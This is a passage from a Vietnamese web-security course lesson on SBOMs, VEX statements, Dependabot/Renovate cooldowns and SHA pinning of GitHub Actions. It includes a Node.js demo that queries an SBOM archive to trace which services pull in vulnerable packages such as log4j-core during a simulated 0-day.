Định dạng: CycloneDX 1.5 | Công cụ sinh: npm cli
Gốc dự án: pkg:npm/labflow-api@1.4.0
Số thành phần production: 4 (eslint thuộc devDependencies đã bị loại bỏ)
  - pkg:npm/body-parser@1.20.3 | license=MIT | SHA-512=87c1e317ec3ec6c4...
  - pkg:npm/express@4.21.2 | license=MIT | SHA-512=c39c45738e452441...
  - pkg:npm/mini-merge@1.2.1 | license=MIT | SHA-512=47bac2e082d9835d...
  - pkg:npm/qs@6.13.0 | license=BSD-3-Clause | SHA-512=1b90b5a16c612ee0...

Cây phụ thuộc (dependencies graph trong CycloneDX):
  labflow-api@1.4.0 -&gt; [express@4.21.2, mini-merge@1.2.1]
  express@4.21.2 -&gt; [body-parser@1.20.3, qs@6.13.0]

=== So sánh với SBOM SPDX (đủ cả devDependencies) ===
Định dạng: SPDX-2.3 | Tổng packages (gồm cả gốc + dev): 6 | Có eslint: true</div>

<p>Nhìn kỹ kết quả mà <code>npm sbom</code> tự động tạo ra chỉ từ <code>package-lock.json</code>: nó tự chuyển mã băm SRI dạng base64 của npm sang chuỗi thập lục phân <code>SHA-512</code> chuẩn CycloneDX, giữ nguyên giấy phép <code>license</code> (giúp phát hiện sớm giấy phép ràng buộc như AGPL trước khi phát hành), loại sạch <code>eslint</code> khi truyền <code>--omit=dev</code>, và ghi lại đầy đủ đồ thị phụ thuộc bắc cầu (<code>express@4.21.2 -&gt; [body-parser@1.20.3, qs@6.13.0]</code>).</p>

<h3>5. Dùng SBOM và VEX trong sự cố 0-day thật (và bên Spring Boot)</h3>
<p>Sinh ra tệp SBOM rồi vứt nằm im trong log build thì chẳng giúp ích cho ai. Sức mạnh thật sự của SBOM chỉ xuất hiện khi bạn <strong>lưu tập trung SBOM của mọi bản phát hành vào một kho kiểm kê nội bộ</strong> (chẳng hạn <strong>OWASP Dependency-Track</strong>) và ghép nó với <strong>VEX (Vulnerability Exploitability eXchange — Tuyên bố khả năng khai thác lỗ hổng)</strong>.</p>
<p>Vì sao cần VEX đi kèm SBOM? Nhớ lại khái niệm <em>reachability (khả năng chạm tới mã lỗi)</em> ở <a href="/courses/web-security/learn?lessonSlug=sec-8-1-npm-audit">Bài 8.1</a>: SBOM chỉ trả lời câu hỏi kiểm kê <em>"Thành phần X có nằm trong dịch vụ này không?"</em> (có hoặc không). Còn <strong>tuyên bố VEX</strong> trả lời câu hỏi thực chiến <em>"Dịch vụ này có thực sự bị khai thác bởi CVE-Y hay không?"</em>. Không có VEX, máy quét sẽ réo cùng một báo động giả ở mọi bản build dù đội kỹ thuật đã kiểm chứng hàm lỗi không hề chạy.</p>
<p>Có nhiều định dạng VEX và <strong>từ vựng của chúng không dùng lẫn được</strong>:</p>
<table>
<thead><tr><th>Ý nghĩa</th><th>OpenVEX (<code>status</code>) / CSAF</th><th>CycloneDX (<code>analysis.state</code>)</th></tr></thead>
<tbody>
<tr><td>Đang điều tra</td><td><code>under_investigation</code></td><td><code>in_triage</code></td></tr>
<tr><td>Khai thác được, phải xử lý</td><td><code>affected</code> (CSAF: <code>known_affected</code>)</td><td><code>exploitable</code></td></tr>
<tr><td>Không khai thác được</td><td><code>not_affected</code> (CSAF: <code>known_not_affected</code>)</td><td><code>not_affected</code> hoặc <code>false_positive</code></td></tr>
<tr><td>Đã vá</td><td><code>fixed</code></td><td><code>resolved</code></td></tr>
<tr><td>Lý do "mã lỗi không bao giờ chạy"</td><td><code>vulnerable_code_not_in_execute_path</code></td><td><code>code_not_reachable</code></td></tr>
</tbody>
</table>
<p>Bài này dùng <strong>từ vựng OpenVEX</strong>. Tệp <code>vex-catalog.json</code> trong Demo 4 là <strong>định dạng giản lược để dạy học</strong>, không phải tài liệu OpenVEX, CSAF hay CycloneDX hợp lệ: nó chỉ khớp theo <code>service</code> + <code>purl</code>, trong khi tuyên bố thật còn gắn với một lỗ hổng cụ thể — "không bị ảnh hưởng" của CVE này tuyệt đối không được che CVE khác.</p>

<div class="lz-map">
<div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">Sinh tự động lúc build trong CI</div><div class="lz-nsub">Chạy <code>npm sbom</code>, plugin CycloneDX Maven hoặc <code>syft</code> ở mỗi lần phát hành để SBOM khớp tuyệt đối với bản triển khai.</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">Lưu trong kho SBOM nội bộ</div><div class="lz-nsub">Đẩy <code>*.cdx.json</code> lên Dependency-Track hoặc kho artifact nội bộ — tuyệt đối không công khai ra internet.</div></div></div>
<div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">Đối chiếu lỗ hổng liên tục</div><div class="lz-nsub">Khi CVE mới nổ ra đêm thứ Sáu, truy vấn theo PURL trên toàn bộ dịch vụ trong vài mili-giây mà không cần SSH vào máy chủ.</div></div></div>
<div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle">Phân loại &amp; gắn quyết định VEX</div><div class="lz-nsub">Vá khẩn dịch vụ <code>affected</code>; ghi nhận lý do <code>not_affected</code> bằng VEX ở nơi đã chứng minh không thể khai thác.</div></div></div>
</div>

<p>Hãy chạy <strong>Demo 4</strong> — một buổi diễn tập 0-day đêm thứ Sáu trên ba dịch vụ (API Node.js, web Next.js và dịch vụ thanh toán Spring Boot). Để ý hàm <code>findDependencyPath</code>: nó dùng thuật toán tìm kiếm theo chiều rộng <strong>BFS (Breadth-First Search)</strong> với một hàng đợi <code>queue</code> duyệt qua đồ thị <code>dependencies</code> từ gốc ứng dụng tới gói lỗi, nhờ đó kỹ sư trực sự cố nhìn thấy ngay <em>thư viện trực tiếp nào</em> đã kéo gói lỗi bắc cầu vào dự án:</p>
<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-8-3-dependabot/04-sbom-incident-query.mjs</span>
<span class="tok-comment">// Diễn tập ứng phó 0-day đêm thứ Sáu: đọc kho tệp SBOM CycloneDX (*.cdx.json) + VEX để tra cứu trong vài mili-giây.</span>

import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';

const archiveDir = fs.mkdtempSync(path.join(os.tmpdir(), 'sec-8-3-archive-'));

const artifacts = [
  {
    file: 'labflow-api.cdx.json',
    sbom: {
      bomFormat: 'CycloneDX',
      specVersion: '1.5',
      metadata: {
        component: { 'bom-ref': 'labflow-api@1.4.0', name: 'labflow-api (Node.js)', purl: 'pkg:npm/labflow-api@1.4.0' },
      },
      components: [
        { 'bom-ref': 'express@4.21.2', purl: 'pkg:npm/express@4.21.2' },
        { 'bom-ref': 'report-kit@2.0.0', purl: 'pkg:npm/report-kit@2.0.0' },
        { 'bom-ref': 'mini-merge@1.2.0', purl: 'pkg:npm/mini-merge@1.2.0' },
      ],
      dependencies: [
        { ref: 'labflow-api@1.4.0', dependsOn: ['express@4.21.2', 'report-kit@2.0.0'] },
        { ref: 'report-kit@2.0.0', dependsOn: ['mini-merge@1.2.0'] },
      ],
    },
  },
  {
    file: 'labflow-web.cdx.json',
    sbom: {
      bomFormat: 'CycloneDX',
      specVersion: '1.5',
      metadata: {
        component: { 'bom-ref': 'labflow-web@2.1.0', name: 'labflow-web (Next.js)', purl: 'pkg:npm/labflow-web@2.1.0' },
      },
      components: [
        { 'bom-ref': 'next@15.1.0', purl: 'pkg:npm/next@15.1.0' },
        { 'bom-ref': 'mini-merge@1.2.0', purl: 'pkg:npm/mini-merge@1.2.0' },
      ],
      dependencies: [
        { ref: 'labflow-web@2.1.0', dependsOn: ['next@15.1.0', 'mini-merge@1.2.0'] },
      ],
    },
  },
  {
    file: 'billing-service.cdx.json',
    sbom: {
      bomFormat: 'CycloneDX',
      specVersion: '1.5',
      metadata: {
        component: { 'bom-ref': 'billing-service@3.2.0', name: 'billing-service (Spring Boot)', purl: 'pkg:maven/com.example/billing-service@3.2.0' },
      },
      components: [
        { 'bom-ref': 'spring-boot-starter-web@3.3.5', purl: 'pkg:maven/org.springframework.boot/spring-boot-starter-web@3.3.5' },
        { 'bom-ref': 'legacy-pdf-exporter@1.0.2', purl: 'pkg:maven/com.example/legacy-pdf-exporter@1.0.2' },
        { 'bom-ref': 'log4j-core@2.14.1', purl: 'pkg:maven/org.apache.logging.log4j/log4j-core@2.14.1' },
      ],
      dependencies: [
        { ref: 'billing-service@3.2.0', dependsOn: ['spring-boot-starter-web@3.3.5', 'legacy-pdf-exporter@1.0.2'] },
        { ref: 'legacy-pdf-exporter@1.0.2', dependsOn: ['log4j-core@2.14.1'] },
      ],
    },
  },
];

<span class="tok-comment">// Định dạng giản lược dùng từ vựng OpenVEX; không phải tệp OpenVEX / CSAF / CycloneDX hợp lệ.</span>
const vexStatements = [
  {
    service: 'labflow-web (Next.js)',
    purl: 'pkg:npm/mini-merge@1.2.0',
    advisory: 'CVE-DEMO-2026-0001',
    state: 'not_affected',
    justification: 'vulnerable_code_not_in_execute_path',
    detail: 'Chỉ dùng ở script build tĩnh nội bộ, không nhận JSON từ người dùng.',
  },
];

for (const a of artifacts) {
  fs.writeFileSync(path.join(archiveDir, a.file), JSON.stringify(a.sbom, null, 2));
}
fs.writeFileSync(path.join(archiveDir, 'vex-catalog.json'), JSON.stringify(vexStatements, null, 2));

<span class="tok-comment">// Tìm đường đi phụ thuộc từ gốc ứng dụng tới gói đích bằng BFS</span>
function findDependencyPath(sbom, targetRef) {
  const root = sbom.metadata.component['bom-ref'];
  const adj = new Map(sbom.dependencies.map((d) =&gt; [d.ref, d.dependsOn]));
  const queue = [[root]];
  const visited = new Set([root]);
  while (queue.length &gt; 0) {
    const cur = queue.shift();
    const last = cur[cur.length - 1];
    if (last === targetRef) return cur;
    for (const next of adj.get(last) || []) {
      if (!visited.has(next)) {
        visited.add(next);
        queue.push([...cur, next]);
      }
    }
  }
  return [root, '...', targetRef];
}

function querySbomArchive(dir, targetPurl) {
  const files = fs.readdirSync(dir).filter((f) =&gt; f.endsWith('.cdx.json')).sort();
  const vexList = JSON.parse(fs.readFileSync(path.join(dir, 'vex-catalog.json'), 'utf8'));
  const hits = [];

  for (const file of files) {
    const sbom = JSON.parse(fs.readFileSync(path.join(dir, file), 'utf8'));
    <span class="tok-comment">// Giản lược để dạy: chỉ khớp đúng một phiên bản. Cảnh báo thật phải khớp tên gói + DẢI phiên bản.</span>
    const comp = sbom.components.find((c) =&gt; c.purl === targetPurl);
    if (!comp) continue;
    const serviceName = sbom.metadata.component.name;
    const depPath = findDependencyPath(sbom, comp['bom-ref']);
    const vex = vexList.find((v) =&gt; v.service === serviceName &amp;&amp; v.purl === targetPurl);
    hits.push({
      file,
      service: serviceName,
      path: depPath.join(' -&gt; '),
      vexStatus: vex ? &#96;&#36;{vex.state} (&#36;{vex.justification})&#96; : 'affected (CHUA CO VEX MIEN NHIEM — CAN VA NGAY)',
      note: vex ? vex.detail : 'Gói tồn tại trong SBOM production và chưa có bằng chứng không khai thác được.',
    });
  }
  return { totalFiles: files.length, hits };
}

const alerts = [
  { label: 'Sự cố 1 (npm bắc cầu)', purl: 'pkg:npm/mini-merge@1.2.0' },
  { label: 'Sự cố 2 (Log4Shell — CVE-2021-44228)', purl: 'pkg:maven/org.apache.logging.log4j/log4j-core@2.14.1' },
];

for (const alert of alerts) {
  const res = querySbomArchive(archiveDir, alert.purl);
  console.log(&#96;&#92;n=== TRA CỨU KHẨN: &#36;{alert.label} ===&#96;);
  console.log(&#96;PURL cần tìm: &#36;{alert.purl} (quét &#36;{res.totalFiles} tệp SBOM, khớp: &#36;{res.hits.length})&#96;);
  for (const h of res.hits) {
    console.log(&#96;  * Dịch vụ : &#36;{h.service} [&#36;{h.file}]&#96;);
    console.log(&#96;    Đường đi: &#36;{h.path}&#96;);
    console.log(&#96;    VEX     : &#36;{h.vexStatus}&#96;);
    console.log(&#96;    Ghi chú : &#36;{h.note}&#96;);
  }
}

fs.rmSync(archiveDir, { recursive: true, force: true });</code></pre>
<div class="out">=== TRA CỨU KHẨN: Sự cố 1 (npm bắc cầu) ===
PURL cần tìm: pkg:npm/mini-merge@1.2.0 (quét 3 tệp SBOM, khớp: 2)
  * Dịch vụ : labflow-api (Node.js) [labflow-api.cdx.json]
    Đường đi: labflow-api@1.4.0 -&gt; report-kit@2.0.0 -&gt; mini-merge@1.2.0
    VEX     : affected (CHUA CO VEX MIEN NHIEM — CAN VA NGAY)
    Ghi chú : Gói tồn tại trong SBOM production và chưa có bằng chứng không khai thác được.
  * Dịch vụ : labflow-web (Next.js) [labflow-web.cdx.json]
    Đường đi: labflow-web@2.1.0 -&gt; mini-merge@1.2.0
    VEX     : not_affected (vulnerable_code_not_in_execute_path)
    Ghi chú : Chỉ dùng ở script build tĩnh nội bộ, không nhận JSON từ người dùng.

=== TRA CỨU KHẨN: Sự cố 2 (Log4Shell — CVE-2021-44228) ===
PURL cần tìm: pkg:maven/org.apache.logging.log4j/log4j-core@2.14.1 (quét 3 tệp SBOM, khớp: 1)
  * Dịch vụ : billing-service (Spring Boot) [billing-service.cdx.json]
    Đường đi: billing-service@3.2.0 -&gt; legacy-pdf-exporter@1.0.2 -&gt; log4j-core@2.14.1
    VEX     : affected (CHUA CO VEX MIEN NHIEM — CAN VA NGAY)
    Ghi chú : Gói tồn tại trong SBOM production và chưa có bằng chứng không khai thác được.</div>

<div class="callout danger"><p><strong>Đừng bê kiểu khớp chuỗi chính xác của Demo 4 vào sự cố thật.</strong> Nó chỉ tìm ra đúng một phiên bản. Cảnh báo thật bao một <em>dải</em>: Log4Shell (<code>CVE-2021-44228</code>) ảnh hưởng <code>log4j-core</code> từ <code>2.0-beta9</code> đến trước <code>2.15.0</code>, trừ các bản vá backport (<code>2.12.2</code> trở lên trong nhánh 2.12.x, <code>2.3.1</code> trở lên trong nhánh 2.3.x). Chỉ tìm <code>2.14.1</code> là âm thầm bỏ sót dịch vụ đang chạy <code>2.13.3</code> hay <code>2.14.0</code>.</p>
<table>
<thead><tr><th><code>log4j-core</code> trong SBOM</th><th>Tìm chính xác 2.14.1</th><th>Dính CVE-2021-44228?</th></tr></thead>
<tbody>
<tr><td>2.14.1</td><td>Thấy</td><td>Có</td></tr>
<tr><td>2.14.0</td><td>Bỏ sót</td><td>Có</td></tr>
<tr><td>2.13.3</td><td>Bỏ sót</td><td>Có</td></tr>
<tr><td>2.12.2</td><td>Bỏ sót</td><td>Không (backport)</td></tr>
</tbody>
</table>
<p>Hãy khớp theo <strong>tên gói và dải phiên bản</strong> bằng công cụ hiểu advisory: Dependency-Track, Grype (<code>grype sbom:./app.cdx.json</code>) hoặc <code>osv-scanner</code>. Và "ngoài dải của CVE này" chưa phải là xong: 2.15.0 vá chưa trọn, nên hãy nâng lên bản mới nhất (tối thiểu 2.17.1 ở nhánh chính).</p></div>

<p><strong>Bên Spring Boot / Java:</strong> bắt đầu từ <strong>Spring Boot 3.3</strong>, cơ chế sinh SBOM đã được tích hợp thẳng vào framework (xem thêm khoá <a href="/courses/spring-boot">Spring Boot</a>). Vì <code>spring-boot-starter-parent</code> quản lý sẵn phiên bản và cấu hình cho <code>cyclonedx-maven-plugin</code>, bạn chỉ cần khai báo plugin này trong <code>pom.xml</code> rồi chạy <code>mvn package</code> — Spring Boot tự động sinh tệp <code>META-INF/sbom/application.cdx.json</code> đóng gói ngay bên trong tệp JAR thực thi! Còn về cập nhật tự động, cả Dependabot (<code>package-ecosystem: "maven"</code> hoặc <code>"gradle"</code>) lẫn Renovate đều hiểu trực tiếp <code>pom.xml</code> và <code>build.gradle</code> (đoạn mã minh hoạ — không chạy trong bài; cùng vai trò với Demo 3 ở trên):</p>
<pre><code class="language-html"><span class="tok-comment">&lt;!-- pom.xml (Spring Boot 3.3+) — đoạn minh hoạ không chạy trong bài --&gt;</span>
&lt;build&gt;
  &lt;plugins&gt;
    &lt;plugin&gt;
      &lt;groupId&gt;org.cyclonedx&lt;/groupId&gt;
      &lt;artifactId&gt;cyclonedx-maven-plugin&lt;/artifactId&gt;
    &lt;/plugin&gt;
  &lt;/plugins&gt;
&lt;/build&gt;</code></pre>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — mở công khai <code>/actuator/sbom</code> hoặc đặt tệp <code>sbom.json</code> trong thư mục <code>public/</code> của web.</strong> Spring Boot Actuator cung cấp sẵn endpoint <code>/actuator/sbom</code> rất tiện, và không ít đội vô tình mở công khai nó ra internet chung với API chính. Làm vậy chẳng khác nào đưa tận tay kẻ xấu bản kê chính xác từng thư viện và số phiên bản đang chạy trên server — vừa có CVE mới là kẻ xấu biết ngay mục tiêu để tấn công. Hãy lưu SBOM trong kho artifact CI nội bộ, Dependency-Track, hoặc cổng quản trị nội bộ có xác thực, và chỉ gửi riêng cho khách hàng doanh nghiệp khi được yêu cầu.</p></div>

<h3>6. Cách phát hiện cấu hình thiếu, vá nhầm hay gặp và biến thể nâng cao</h3>
<p><strong>Cách phát hiện lỗ hổng cấu hình chuỗi cung ứng trong kho mã của bạn:</strong> ngoài việc chạy script kiểm toán như Demo 2, các đội chuyên nghiệp gắn thêm các bộ kiểm tĩnh gọn nhẹ vào CI: <strong><code>zizmor</code></strong> (kiểm bảo mật workflow: action chưa ghim SHA, quyền <code>GITHUB_TOKEN</code> quá rộng, chèn lệnh qua template, action có lỗ hổng đã biết), <strong><code>actionlint</code></strong> (kiểm tính đúng đắn: cú pháp workflow, biểu thức, shellcheck cho khối <code>run:</code> và một số lỗi chèn lệnh; nó <em>không</em> kiểm ghim SHA hay quyền quá rộng), <strong>OpenSSF Scorecard</strong> (chấm điểm tự động các tiêu chí Dependency-Update-Tool, Pinned-Dependencies, Token-Permissions, Vulnerabilities), và <strong><code>syft</code> / <code>trivy sbom</code></strong> để soi trọn vẹn thành phần bên trong ảnh Docker sau khi build.</p>

<table>
<thead>
<tr>
<th>Cách làm CHƯA ĐỦ mà nhiều người tưởng đủ</th>
<th>Vì sao vẫn hở</th>
<th>Cách làm đúng</th>
</tr>
</thead>
<tbody>
<tr>
<td>Chỉ bật <strong>Dependabot alerts</strong> mà không cấu hình cập nhật tự động.</td>
<td>Cảnh báo nằm mốc nhiều tháng không ai mở; không có PR tự tạo nên không gì được test hay vá.</td>
<td>Bật <strong>security updates</strong> + <strong>version updates</strong> theo lịch, kèm <code>groups</code>, <code>cooldown</code> và cam kết thời hạn xử lý (SLA).</td>
</tr>
<tr>
<td>Bật <code>automerge: true</code> cho mọi gói với <code>cooldown: 0</code>.</td>
<td>Bản gói bị chiếm tài khoản vừa đăng 2 giờ (như <code>ua-parser-js</code> hay <code>chalk</code>/<code>debug</code>) có thể bị tự gộp trước khi npm kịp gỡ.</td>
<td>Đặt <code>cooldown</code> / <code>minimumReleaseAge</code> 7–14 ngày cho nhánh auto-merge, bắt buộc CI chạy <code>npm ci --ignore-scripts</code> + test xanh, và luôn duyệt tay bản major.</td>
</tr>
<tr>
<td>Ghim GitHub Actions bằng major tag kiểu <code>@v4</code> hoặc <code>@v45</code>.</td>
<td>Git tag là con trỏ đổi đích được — kẻ xấu chiếm repo có thể dời <code>@v45</code> sang mã độc (<code>CVE-2025-30066</code>).</td>
<td>Ghim bằng mã commit SHA 40 ký tự kèm comment <code># vX.Y.Z</code>, thu hẹp <code>permissions</code> và bật <code>github-actions</code> trong Dependabot/Renovate.</td>
</tr>
<tr>
<td>Sinh SBOM thủ công một lần từ <code>package.json</code>.</td>
<td><code>package.json</code> thiếu toàn bộ gói bắc cầu lẫn phiên bản khoá cứng, và tệp làm tay sẽ lỗi thời ngay sprint kế tiếp.</td>
<td>Sinh CycloneDX/SPDX tự động trong CI cho mỗi bản phát hành từ <code>package-lock.json</code> (<code>npm sbom --package-lock-only</code>) hoặc từ ảnh Docker cuối cùng.</td>
</tr>
<tr>
<td>Chỉ sinh SBOM cho Node.js mà bỏ quên ảnh nền Docker (hoặc mở công khai <code>/actuator/sbom</code>).</td>
<td>Mù hoàn toàn trước lỗ hổng ở thư viện OS như <code>openssl</code>/<code>curl</code> trong container; mở công khai SBOM lại giúp kẻ xấu trinh sát.</td>
<td>Sinh SBOM ở cấp container image (<code>syft</code>/<code>trivy</code>), bật hệ sinh thái <code>docker</code> trong Dependabot/Renovate và lưu SBOM trong kho nội bộ.</td>
</tr>
</tbody>
</table>

<p><strong>Các biến thể nâng cao mà phỏng vấn viên và khách hàng doanh nghiệp hay hỏi:</strong></p>
<ul>
<li><strong>SBOM cấp ứng dụng vs SBOM cấp container:</strong> <code>npm sbom</code> chỉ nhìn thấy các gói JavaScript trong <code>package-lock.json</code>. Container chạy trên VPS của bạn (xem thêm khoá <a href="/courses/docker">Docker</a> và <a href="/courses/cloud-container-security">Cloud, Container &amp; Kubernetes Security</a>) còn chứa hàng chục thư viện Linux (<code>openssl</code>, <code>zlib</code>, <code>glibc</code>/<code>musl</code>) và chính runtime Node.js. Công cụ như <strong>Syft</strong> hoặc <strong>Trivy</strong> quét trực tiếp ảnh container sau khi build để gộp cả tầng hệ điều hành lẫn tầng ứng dụng vào cùng một SBOM.</li>
<li><strong>Ký số SBOM (Signed SBOM attestations — Sigstore Cosign &amp; SLSA):</strong> Một tệp JSON trơn lưu cạnh bản phát hành vẫn có thể bị chỉnh sửa nếu kho lưu bị xâm nhập. Các pipeline đạt chuẩn bảo mật cao ký mật mã lên SBOM và gắn chặt chữ ký đó với mã băm digest bất biến (<code>sha256:...</code>) của ảnh container trên registry.</li>
<li><strong>Áp lực pháp lý &amp; hợp đồng bạn sẽ gặp khi đi OJT:</strong> Sắc lệnh Hành pháp <strong>US Executive Order 14028</strong> (tháng 5/2021) thúc đẩy yêu cầu nộp SBOM cho phần mềm cung cấp cho cơ quan liên bang Mỹ, còn <strong>EU Cyber Resilience Act (CRA)</strong> của Liên minh châu Âu đặt ra nghĩa vụ lập SBOM và xử lý lỗ hổng cho sản phẩm số bán vào thị trường EU. Vì vậy nhiều khách hàng lớn của các công ty gia công phần mềm đưa thẳng mục "xuất SBOM chuẩn CycloneDX hoặc SPDX cho mỗi bản bàn giao" vào checklist nghiệm thu.</li>
</ul>
<p>Tự động cập nhật và SBOM giúp bạn kiểm soát hàng trăm thư viện — nhưng cách đơn giản nhất để giảm rủi ro chuỗi cung ứng vẫn là cài ít thư viện thừa ngay từ đầu. Xem tiếp <a href="/courses/web-security/learn?lessonSlug=sec-8-4-it-phu-thuoc">Bài 8.4</a> để biết cách đánh giá một gói trước khi gõ <code>npm install</code>.</p>

<h3>Ở công ty làm thế nào</h3>
<p>Khi đi thực tập OJT hoặc làm backend chính thức trong đội sản phẩm (xem thêm <a href="/courses/devsecops">DevSecOps: Security in CI/CD</a> và <a href="/courses/github-actions">GitHub Actions</a>), quản trị cập nhật và SBOM chạy thành nề nếp cố định:</p>
<ul>
<li><strong>Khung giờ cập nhật gom nhóm hằng tuần:</strong> Renovate hoặc Dependabot mở các PR đã gom nhóm vào sáng thứ Hai với cooldown 7 ngày (14 ngày cho nhánh dev tooling tự gộp), giới hạn tối đa 5 PR mở cùng lúc để lập trình viên thật sự đọc diff thay vì tắt thông báo.</li>
<li><strong>Làn ưu tiên cho CVE thật:</strong> Bản vá bảo mật đã xác nhận tự động bỏ qua cooldown và bắn cảnh báo vào kênh Slack/Teams kèm thời hạn xử lý rõ ràng (ví dụ phân loại ngay các cảnh báo Critical/High ở production thay vì chờ thứ Hai).</li>
<li><strong>Ép ghim SHA cho GitHub Actions ngay tại CI:</strong> <code>zizmor</code> chạy ở mọi PR và được đặt làm <strong>check bắt buộc</strong> qua branch protection (hoặc ruleset), nên workflow còn action bên thứ ba dùng tag <code>@v4</code> hay quyền quá rộng sẽ không gộp được; nhớ dọn các lỗi cũ trước. <strong>OpenSSF Scorecard</strong> dùng để theo dõi điểm của kho theo thời gian — tự nó không chặn PR.</li>
<li><strong>Thu thập SBOM tự động lúc build:</strong> Mỗi workflow phát hành production chạy <code>npm sbom --package-lock-only --sbom-format cyclonedx --omit=dev</code> (hoặc <code>syft</code> trên ảnh Docker) rồi đẩy tệp <code>.cdx.json</code> về máy chủ <strong>OWASP Dependency-Track</strong> nội bộ — giúp đội bảo mật và kỹ sư trực sự cố tra cứu phạm vi 0-day trên toàn bộ kho mã nguồn trong vài mili-giây.</li>
</ul>

<h3>Phỏng vấn viên sẽ hỏi</h3>
<ul>
<li><strong>Câu 1: Dependabot khác gì Renovate, và vì sao cần cấu hình <code>cooldown</code> (<code>minimumReleaseAge</code>) khi tự động cập nhật?</strong><br>
<em>Ý trả lời ngắn:</em> Dependabot có sẵn trên GitHub, cấu hình nhanh bằng <code>.github/dependabot.yml</code>; còn Renovate chạy đa nền tảng (GitHub, GitLab, Bitbucket…) và tuỳ biến gom nhóm, regex manager, Dependency Dashboard mạnh hơn. Đặt thời gian chờ (3–14 ngày) giúp trì hoãn bản cập nhật thường để cộng đồng và kho gói kịp phát hiện, gỡ bỏ các bản bị chiếm tài khoản mới đăng, trong khi bản vá bảo mật CVE thật vẫn bỏ qua thời gian chờ để vá ngay. Nó không che việc phân giải gói bắc cầu hay lệnh cài tay; phần đó cần <code>min-release-age</code> của npm, review lockfile và <code>npm ci</code>.</li>
<li><strong>Câu 2: Vì sao viết <code>uses: some-org/action@v4</code> trong GitHub Actions lại nguy hiểm, và xử lý thế nào để không phải cập nhật tay khổ sở?</strong><br>
<em>Ý trả lời ngắn:</em> Git tag như <code>@v4</code> là nhãn có thể dời sang commit khác — nếu kho action bị chiếm quyền, kẻ xấu có thể âm thầm trỏ <code>@v4</code> sang mã độc để đánh cắp bí mật CI (như vụ <code>tj-actions/changed-files</code> tháng 3/2025, <code>CVE-2025-30066</code>). Cách xử lý là ghim từng action bên thứ ba theo mã commit SHA đủ 40 ký tự kèm comment phiên bản (<code># v4.2.2</code>), giới hạn quyền <code>GITHUB_TOKEN</code> tối thiểu, và bật <code>package-ecosystem: "github-actions"</code> trong Dependabot (hoặc digest pinning của Renovate) để bot tự mở PR cập nhật SHA. Nhớ nêu giới hạn: vẫn phải đọc diff (ghim không biến commit xấu thành tốt, cũng không khoá action con hay mã tải lúc chạy), và Dependabot alerts không cảnh báo cho action ghim SHA.</li>
<li><strong>Câu 3: SBOM là gì, giúp ích ra sao khi nổ ra 0-day kiểu Log4Shell, và VEX bổ sung điều gì cho SBOM?</strong><br>
<em>Ý trả lời ngắn:</em> SBOM (Bảng kê thành phần phần mềm, chuẩn CycloneDX hoặc SPDX) là tệp máy đọc được liệt kê mọi thành phần trực tiếp lẫn bắc cầu, phiên bản, mã băm và cây phụ thuộc bằng mã định danh PURL. Khi 0-day như Log4Shell nổ ra, đội kỹ thuật chỉ cần truy vấn kho SBOM trong vài giây để biết chính xác dịch vụ nào bị dính thay vì lục từng máy chủ. <strong>VEX</strong> bổ sung cho SBOM bằng cách ghi rõ gói có mặt đó có thực sự khai thác được không (<code>affected</code> hay <code>not_affected</code> kèm lý do theo OpenVEX như <code>vulnerable_code_not_in_execute_path</code>; CycloneDX thì dùng <code>exploitable</code> và <code>code_not_reachable</code>), giảm triệt để báo động giả.</li>
</ul>

<h3>🧪 Thực hành (15–20 phút)</h3>
<div class="callout ok">
<ol>
<li>Chạy <code>node chay/sec-8-3-dependabot/01-cooldown-and-grouping.mjs</code> và so sánh Kịch bản A với Kịch bản B. Sau đó sửa mảng <code>candidateUpdates</code> để thêm một bản patch mới đăng cách đây 1 giờ cho một gói bất kỳ, rồi chạy lại để kiểm chứng Kịch bản B giữ nó ở trạng thái <code>PENDING COOLDOWN</code>.</li>
<li>Chạy <code>node chay/sec-8-3-dependabot/02-pin-actions-audit.mjs</code>. Thử thêm một dòng action thứ tư chưa ghim SHA vào biến <code>vulnerableWorkflow</code> (ví dụ <code>- uses: actions/cache@v4</code>) rồi chạy lại xem bộ kiểm toán có phát hiện đúng dòng mới thêm không.</li>
<li>Chạy <code>node chay/sec-8-3-dependabot/03-generate-sbom.mjs</code> để xem SBOM thật chuẩn CycloneDX 1.5 và SPDX-2.3 do chính <code>npm sbom</code> sinh ra. Tiếp theo, mở một dự án Node.js thật trên máy bạn đã có <code>package-lock.json</code> và chạy thử <code>npm sbom --package-lock-only --sbom-format cyclonedx --omit=dev &gt; sbom.cdx.json</code> (xoá tệp tạm sau khi xem hoặc thêm vào <code>.gitignore</code>).</li>
<li>Chạy <code>node chay/sec-8-3-dependabot/04-sbom-incident-query.mjs</code>. Thêm object sau vào mảng <code>vexStatements</code> rồi chạy lại:
<pre><code class="language-javascript">{
  service: 'labflow-api (Node.js)',
  purl: 'pkg:npm/mini-merge@1.2.0',
  state: 'under_investigation',
  justification: 'pending_analysis',
  detail: 'Đang kiểm tra xem report-kit có đưa dữ liệu người dùng vào mini-merge không.',
}</code></pre>
Cả <code>service</code> lẫn <code>purl</code> phải khớp chính xác, nếu không sẽ không có gì đổi. <code>pending_analysis</code> chỉ là chữ riêng của demo, không phải justification chuẩn (OpenVEX không yêu cầu lý do cho <code>under_investigation</code>). Mục <code>labflow-api</code> lúc này phải hiện <code>under_investigation (pending_analysis)</code>.</li>
</ol>
<p><strong>Đạt khi:</strong> Cả bốn script chạy xong với mã thoát 0; Demo 1 giữ lại bản patch thường mới đăng trong khi vẫn mở PR vá bảo mật cho <code>express</code>; Demo 2 gắn <code>CANH BAO</code> cho mọi tag chưa ghim ở <code>ci-before.yml</code> và báo <code>0</code> action chưa ghim ở <code>ci-after.yml</code>; Demo 3 xuất danh sách thành phần CycloneDX 1.5 hợp lệ kèm SHA-512 không chứa <code>eslint</code>; và Demo 4 in đúng chuỗi phụ thuộc bắc cầu <code>billing-service@3.2.0 -&gt; legacy-pdf-exporter@1.0.2 -&gt; log4j-core@2.14.1</code>.</p>
</div>

<h3>🗂 Thuật ngữ trong bài</h3>
<div class="kv-grid">
